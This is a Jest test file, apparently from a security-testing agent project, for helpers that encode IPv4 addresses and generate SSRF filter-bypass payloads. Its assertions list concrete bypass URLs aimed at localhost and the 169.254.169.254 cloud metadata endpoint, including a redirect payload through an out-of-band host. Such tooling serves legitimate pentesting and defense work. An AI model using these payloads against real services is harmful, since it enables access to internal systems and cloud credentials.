import {
  ipv4_to_int,
  ipv4_to_decimal,
  ipv4_to_octal,
  ipv4_to_hex,
  ipv4_to_short,
  build_ip_obfuscation_payloads,
  build_parser_confusion_payloads,
  build_redirect_ssrf_payload,
  build_ssrf_bypass_payloads,
} from '../../apps/agents/vuln-ssrf/ssrf-bypass';

describe('ssrf-bypass: IP 진법 변환', () => {
  it('127.0.0.1을 정확한 십진/16진으로 변환', () => {
    expect(ipv4_to_int('127.0.0.1')).toBe(2130706433);
    expect(ipv4_to_decimal('127.0.0.1')).toBe('2130706433');
    expect(ipv4_to_hex('127.0.0.1')).toBe('0x7f000001');
  });

  it('169.254.169.254를 정확한 십진으로 변환', () => {
    // 169*2^24 + 254*2^16 + 169*2^8 + 254 = 2852039166
    expect(ipv4_to_decimal('169.254.169.254')).toBe('2852039166');
  });

  it('8진 dotted 표기는 각 옥텟을 0 접두 8진수로 만든다', () => {
    // 127 -> 0177, 0 -> 0000, 1 -> 0001
    expect(ipv4_to_octal('127.0.0.1')).toBe('0177.0000.0000.0001');
  });

  it('short 표기는 127.0.0.1을 127.1로 축약', () => {
    expect(ipv4_to_short('127.0.0.1')).toBe('127.1');
  });

  it('잘못된 IP는 null 반환 (경계값)', () => {
    expect(ipv4_to_int('999.0.0.1')).toBeNull();
    expect(ipv4_to_int('127.0.0')).toBeNull();
    expect(ipv4_to_int('a.b.c.d')).toBeNull();
    expect(ipv4_to_decimal('256.256.256.256')).toBeNull();
  });
});

describe('ssrf-bypass: 페이로드 생성', () => {
  it('IP 난독화 페이로드에 십진/16진/nip.io/IPv6 매핑이 포함된다', () => {
    const payloads = build_ip_obfuscation_payloads('127.0.0.1');
    expect(payloads).toContain('http://2130706433/');
    expect(payloads).toContain('http://0x7f000001/');
    expect(payloads).toContain('http://127.0.0.1.nip.io/');
    expect(payloads).toContain('http://[::ffff:127.0.0.1]/');
    expect(payloads).toContain('http://[::1]/'); // 127.0.0.1 전용
  });

  it('파서 혼동 페이로드는 신뢰 호스트와 내부 대상을 조합한다', () => {
    const payloads = build_parser_confusion_payloads('169.254.169.254', 'good.com');
    expect(payloads).toContain('http://good.com@169.254.169.254/');
    expect(payloads.some((p) => p.includes('#@good.com'))).toBe(true);
  });

  it('redirect SSRF 페이로드는 OOB base에 내부 대상을 인코딩해 붙인다', () => {
    const p = build_redirect_ssrf_payload('http://oob.example/tok', 'http://169.254.169.254/');
    expect(p).toContain('redirect=');
    expect(p).toContain(encodeURIComponent('http://169.254.169.254/'));
    // 기존 쿼리스트링이 있으면 &로 이어붙임
    const p2 = build_redirect_ssrf_payload('http://oob.example/tok?a=1', 'http://x/');
    expect(p2).toContain('?a=1&redirect=');
  });

  it('종합 우회 세트는 localhost와 메타데이터 대상을 모두 커버한다', () => {
    const all = build_ssrf_bypass_payloads();
    expect(all.some((p) => p.includes('2130706433'))).toBe(true); // 127.0.0.1 십진
    expect(all.some((p) => p.includes('2852039166'))).toBe(true); // 메타데이터 십진
    expect(all.length).toBeGreaterThan(8);
  });
});
